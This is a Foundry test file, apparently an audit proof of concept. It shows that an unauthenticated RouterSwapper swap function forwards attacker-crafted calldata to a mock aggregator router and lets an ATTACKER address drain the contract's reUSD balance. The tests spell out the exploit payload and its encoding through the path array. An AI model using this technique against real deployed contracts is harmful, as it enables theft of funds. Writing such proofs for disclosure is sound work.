// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import "forge-std/Test.sol";
import { RouterSwapper } from "src/protocol/swappers/RouterSwapper.sol";

contract MockToken {
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
        totalSupply += amt;
    }

    function approve(address s, uint256 a) external returns (bool) {
        allowance[msg.sender][s] = a;
        return true;
    }

    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a;
        balanceOf[to] += a;
        return true;
    }

    function transferFrom(address f, address t, uint256 a) external returns (bool) {
        if (f != msg.sender) allowance[f][msg.sender] -= a;
        balanceOf[f] -= a;
        balanceOf[t] += a;
        return true;
    }
}

/// Stands in for the external aggregator router. Real aggregators (Odos, 1inch, …)
/// expose pull-from-msg.sender + arbitrary-recipient entry points; this models the
/// minimal capability that matters: the router can move the caller's tokens using
/// the allowance the caller granted it, to a recipient chosen in the calldata.
contract MockRouter {
    event Pulled(address token, address from, address to, uint256 amount);

    function pull(address token, address from, address to, uint256 amount) external {
        MockToken(token).transferFrom(from, to, amount);
        emit Pulled(token, from, to, amount);
    }
}

contract ProofRouterSwapperArbitraryCall is Test {
    // RouterSwapper hardcodes these mainnet addresses.
    address constant REUSD = 0x57aB1E0003F623289CD798B1824Be09a793e4Bec;

    address constant CORE = address(0xC0FFEE);
    address constant ATTACKER = address(0xBADBAD);

    MockRouter router;
    RouterSwapper rs;

    function setUp() public {
        // Put ERC20 code at the hardcoded reUSD address so the constructor's
        // forceApprove(reusd, router) succeeds.
        MockToken template = new MockToken();
        vm.etch(REUSD, address(template).code);

        router = new MockRouter();
        rs = new RouterSwapper(CORE, address(router), "odos");
    }

    /// `RouterSwapper.swap` has no access control and no relationship between the
    /// declared swap arguments and what is actually executed: it decodes raw calldata
    /// out of the `_path` array and forwards it verbatim to `router`, while the
    /// contract holds an unlimited reUSD allowance (and, after the permissionless
    /// `updateApprovals()`, an unlimited allowance for every pair collateral).
    /// Any address can therefore make the swapper execute an arbitrary router call
    /// and sweep whatever balance it is holding.
    function testAnyoneCanForceArbitraryRouterCallAndStealBalance() public {
        // Leftover balance sitting on the swapper, e.g. residual output from a prior
        // repayWithCollateral / leveragedPosition swap.
        uint256 stuck = 50_000e18;
        MockToken(REUSD).mint(address(rs), stuck);

        assertEq(MockToken(REUSD).balanceOf(ATTACKER), 0);
        assertEq(MockToken(REUSD).allowance(address(rs), address(router)), type(uint256).max);

        // Attacker crafts the router calldata they want executed...
        bytes memory payload = abi.encodeCall(MockRouter.pull, (REUSD, address(rs), ATTACKER, stuck));
        // ...and smuggles it through the `address[] _path` encoding the swapper uses.
        address[] memory path = rs.encode(payload, REUSD, REUSD);

        // Unauthenticated: a random EOA, not a pair, not the owner.
        vm.prank(ATTACKER);
        rs.swap(address(0), 0, path, address(0));

        assertEq(MockToken(REUSD).balanceOf(ATTACKER), stuck, "attacker drained the swapper");
        assertEq(MockToken(REUSD).balanceOf(address(rs)), 0);
    }

    /// The declared `amountIn`/`to`/`account` arguments are ignored entirely — proving
    /// the swapper gives no guarantee at all about what the forwarded call does.
    function testSwapArgumentsAreIgnored() public {
        uint256 stuck = 1_000e18;
        MockToken(REUSD).mint(address(rs), stuck);

        // Claim to swap 1 wei on behalf of CORE and deliver to CORE...
        bytes memory payload = abi.encodeCall(MockRouter.pull, (REUSD, address(rs), ATTACKER, stuck));
        address[] memory path = rs.encode(payload, REUSD, REUSD);

        vm.prank(ATTACKER);
        rs.swap(CORE, 1, path, CORE);

        // ...but the full balance went to the attacker.
        assertEq(MockToken(REUSD).balanceOf(CORE), 0);
        assertEq(MockToken(REUSD).balanceOf(ATTACKER), stuck);
    }
}
